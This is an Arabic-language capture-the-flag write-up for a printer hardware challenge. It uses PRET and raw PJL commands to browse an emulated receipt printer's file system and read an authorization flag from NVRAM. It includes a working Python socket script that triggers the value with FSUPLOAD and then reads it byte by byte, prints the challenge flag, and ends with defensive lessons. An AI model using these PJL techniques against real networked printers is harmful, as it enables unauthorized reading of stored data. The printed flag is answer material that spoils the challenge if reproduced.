---
title: "Thermal Receipt — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Hardware"
difficulty: "Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b685bad523941afd8af496dd9}"
tags: [hardware, pjl, printer, pret, nvram]
lang: ar
dir: rtl
---
# Thermal Receipt — HTB Cyber Apocalypse 2026: The Salt Crown

## الملخص السريع

يكشف الهدف عن **بروتوكول طابعة خام** (PJL) على منفذ TCP. باستخدام أداة **PRET** (Printer Exploitation Toolkit) في وضع PJL نتصفّح نظام ملفات ذاكرة الطابعة، فنعثر على *سجلّ إلكتروني* للإيصالات، ونحدّد «المعاملة الصحيحة» (`receipt_0003.txt`) التي يكون رمز التفويض الخاص بها **مخزَّنًا في الذاكرة غير المتطايرة NVRAM** عند العنوان `EJ_AUTH_0421 @ ADDR=53264 LEN=60`. لكن القراءة المباشرة لهذا العنوان تُرجع أصفارًا؛ إذ لا تُملأ الخانة إلا **عند الطلب**. وبقراءة الإيصال نفسه عبر الأمر `@PJL FSUPLOAD` **داخل المهمة ذاتها** «تتذكّر» الطابعة المعاملة وتُنشئ الخانة، فتُرجع بعدها `@PJL RNVRAM ADDRESS=53264…` الرمزَ المكوَّن من 60 بايت — وهو العَلَم.

---

## 1. الاستطلاع (Reconnaissance)

كل ما نملكه هو سلسلة اتصال: `IP:PORT`. ونصّ السيناريو صريح:

> *«هذا تحدٍّ خاص بالطابعات… الخدمة المكشوفة تتحدث ببروتوكول طابعة خام، لذا فإن PRET في وضع PJL هي نقطة البداية المقصودة. وإن كانت الطابعة لا تزال تتذكّر المعاملة الصحيحة، فقد تحمل رمز التفويض…»*

عند أول اتصال: تقبل الخدمة اتصال TCP لكنها تصمت أمام أوامر PJL الساذجة:

```bash
# اتصال TCP فوري، لكن أمر PJL الخام لا يُرجع شيئًا
printf '\x1b%%-12345X@PJL INFO ID\r\n' | nc <IP> <PORT>   # -> لا رد
```

إرسال `@PJL INFO ID` و`@PJL INFO STATUS`، وإغلاق جهة الكتابة نصفيًا، والانتظار 20 ثانية — **لا شيء يعود**. المنفذ مفتوح، والمصافحة تكتمل، لكن أوامر PJL الساذجة لا تحصل على رد.

**البصيرة الأولى:** لا يستجيب المُحاكي إلا لمصافحة PRET المعتمدة على **فاصل ECHO**. تُغلّف PRET كل دفعة أوامر بالأمر `@PJL ECHO <رمز-عشوائي>` وتقرأ حتى ترى الرمز مُرتدًّا؛ ومن دون علامة التزامن هذه لا يُنتج المُحاكي أي مخرجات. لهذا يذكر التحدي PRET صراحةً — فهو ليس تلميحًا بل شرطًا.

### تشغيل PRET (ملاحظة بيئية)

```bash
git clone --depth 1 https://github.com/RUB-NDS/PRET.git
pip install colorama
# على أنظمة Windows أو الطرفيات محدودة اللغة، ينهار شعار الأداة برسالة
# UnicodeEncodeError. الحل: فرض ترميز UTF-8
PYTHONUTF8=1 PYTHONIOENCODING=utf-8 python pret.py <IP>:<PORT> pjl
```

```
Connection to <IP>:<PORT> established
Device:   RiverGate RG-T80II Thermal Receipt Printer
```

نحن نتحدث إلى مُحاكي طابعة **RiverGate RG-T80II Thermal Receipt Printer**.

## 2. تعداد محتويات الطابعة

يكشف وضع PJL في PLET حجم ذاكرة الطابعة على هيئة نظام ملفات:

```
info config        -> MODEL=RG-T80II  FIRMWARE=3.18  PERSONALITY=PJL,PCL,ESC/POS
                      EJOURNAL=ON
info variables     -> LANG=PJL  RET=ON  EJOURNAL=ON  EJINDEX=NVRAM [READONLY]
ls                 -> d  config
                      d  journal
                      -  readme.txt
                      d  spool
```

القيمتان `EJOURNAL=ON` و`EJINDEX=NVRAM` هما الخيط الذي نتتبعه. ويحمل مجلد **journal** الإيصالات المحفوظة:

```
ls journal
  -   17   last.txt
  -  191   receipt_0000.txt
  -  192   receipt_0001.txt
  -  195   receipt_0002.txt
  -  241   receipt_0003.txt
```

يحتوي `last.txt` (17 بايت) ببساطة على **`receipt_0003.txt`** — مؤشر إلى «المعاملة الصحيحة».

## 3. المعاملة الصحيحة

```
cat journal/receipt_0003.txt

EASTREACH RATION KIOSK
------------------------------
DATE: 2026-06-01 00:17:33
GATE: ASH-03
CARGO: BRINE FILTERS
SEAL FEE: 42.10
AUTH CODE: STORED IN NVRAM
NVRAM REF: EJ_AUTH_0421 ADDR=53264 LEN=60
------------------------------
```

تحمل الإيصالات الأخرى (`0000`–`0002`) قيم تفويض مباشرة `AUTH CODE: RG-xxxx-OK`. أما `receipt_0003` فيُحيل رمز تفويضه إلى **NVRAM** عند العنوان **53264** بطول **60**.

## 4. الفخّ: الخانة فارغة حتى يُعاد «تذكّرها»

تستطيع PRET قراءة NVRAM بايتًا بايتًا عبر `@PJL RNVRAM ADDRESS=<n>`. لكن القراءة المباشرة للنطاق الموثَّق تُرجع **أصفارًا بالكامل**:

```python
# قراءة 53264..53323 -> كل بايت DATA=0
```

يكشف مسحٌ موثوق لذاكرة NVRAM عن منطقتين مأهولتين فقط:

- عند `~0x200` (512): سلسلة الإعداد `MODEL=RG-T80II\0FW=3.18\0EJOURNAL=ON`
- عند `53248`: **التسمية** النصية `EJ_AUTH_0421` — لكن **القيمة** عند 53264 صفرية.

إذن الخانة *موجودة* (اسمها هناك) لكن قيمتها لم تُنشأ بعد. وهذا يطابق الصياغة الشرطية في السيناريو: *«**إن** كانت الطابعة لا تزال تتذكّر المعاملة الصحيحة…»*.

> ### مشكلتا موثوقية جديرتان بالتوثيق
> 1. **اقرأ حتى الخمول لا حتى الرمز.** كانت القراءات المبكرة غير متسقة (العنوان نفسه يُرجع `77` ثم `0`). السبب: كسر حلقة الاستقبال فور ظهور رمز ECHO يقطع بيانات ما تزال في الطريق. الحل: القراءة حتى يخمل المقبس (socket) ثم التحليل.
> 2. **يقتطع المُحاكي المهام الكبيرة.** تجميع مئات أوامر `RNVRAM` في مهمة واحدة يُسقط ردودًا. الأفضل كتل صغيرة (~30–50 عنوانًا) لكل اتصال جديد.

## 5. الاستغلال — إطلاق «التذكّر» ثم القراءة

الاختراق الحاسم: تنفيذ إجراء يجعل الطابعة *تلمس* المعاملة **داخل مهمة PJL ذاتها** مباشرةً قبل قراءة NVRAM. وقراءة `receipt_0003.txt` عبر `@PJL FSUPLOAD` تفعل ذلك تمامًا — إذ تُحمِّل `EJ_AUTH_0421` كسولًا إلى NVRAM.

```
baseline               -> ....................................   (أصفار)
after FSUPLOAD rcpt3   -> HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b6…  (امتلأت!)
after FSUPLOAD last    -> ....................................   (أصفار مجددًا)
```

قراءة **receipt_0003** وحدها هي ما يُطلق التحميل. بعدها نقرأ الـ 60 بايت كاملة.

### الحل النهائي

انظر [`solve/solve.py`](solve/solve.py). يُحاكي مصافحة PRET المعتمدة على ECHO مباشرةً عبر المقبس كي نتحكّم في ترتيب الأوامر بدقة (الإطلاق + القراءة في مهمة واحدة):

```python
import socket, time, re, random
HOST, PORT = "TARGET_IP", TARGET_PORT
UEL = b"\x1b%-12345X"; EOL = b"\r\n"

def run(cmds, wait=15.0):
    s = socket.socket(); s.settimeout(3.0); s.connect((HOST, PORT))
    token = "DELIMITER" + str(random.randrange(2**16))
    body = EOL.join(c.encode() for c in cmds)
    s.sendall(UEL + body + EOL + b"@PJL ECHO " + token.encode() + EOL + EOL + UEL)
    data = b""; start = time.time()
    while time.time() - start < wait:
        try:
            chunk = s.recv(65536)
            if not chunk: break
            data += chunk
        except socket.timeout:
            break
    s.close(); return data

trigger = '@PJL FSUPLOAD NAME="0:/journal/receipt_0003.txt" OFFSET=0 SIZE=241'
full = {}
for lo, hi in [(53264, 53294), (53294, 53324)]:
    cmds = [trigger] + [f'@PJL RNVRAM ADDRESS={a}' for a in range(lo, hi)]
    raw = run(cmds)
    for a, v in re.findall(rb"ADDRESS\s*=\s*(\d+)\s+DATA\s*=\s*(\d+)", raw):
        if int(v): full[int(a)] = int(v)
    time.sleep(0.3)

val = bytes(full.get(a, 0) for a in range(53264, 53324))
print(val.split(b"\x00")[0].decode())
```

```
HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b685bad523941afd8af496dd9}
```

## 6. العَلَم

```
HTB{th3rm4l_j0urn4l_r3c4ll_d0079b5b685bad523941afd8af496dd9}
```

## 7. الدروس الدفاعية

- **الطابعات المكشوفة على الشبكة سطح هجوم حقيقي.** تكشف بروتوكولات PJL/PostScript/PCL على المنفذ 9100 عن نظام ملفات، وقراءة/كتابة NVRAM، وبيانات المهام. لا تعرِّض منافذ الطابعة الخام لشبكات غير موثوقة؛ اعزِلها وضَعْ لها جدارًا ناريًا.
- **لا تخزِّن الأسرار في NVRAM أو في سجلّات المهام.** «السجلّات الإلكترونية» المحفوظة وخانات NVRAM تبقى بعد انقطاع الطاقة وتُقرأ عبر أوامر PJL قياسية. عاملها كتخزين غير موثوق ومقروء للجميع.
- **التحميل الكسول ليس تحكّمًا في الوصول.** تأجيل السر حتى «التذكّر» يُخفيه فحسب؛ فأي عميل يستطيع إطلاق مسار التذكّر يستطيع قراءته.

## 8. لماذا صُنِّف «سهلًا» رغم وجود لمسة خفية

التصنيف والأداة (PRET) والموقع (NVRAM) كلها مُعطاة لك. الخطوة الوحيدة غير البديهية هي إدراك أن الخانة **فارغة عند القراءة الباردة** ويجب **استرجاعها بقراءة الإيصال المصدر داخل المهمة ذاتها** — بما يعكس نص السيناريو حرفيًا تقريبًا. وكل ما تبقّى تعدادُ PJL قياسي.

</div>

---

> **بقلم شاكر محمود** — HTB وإنستغرام: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)
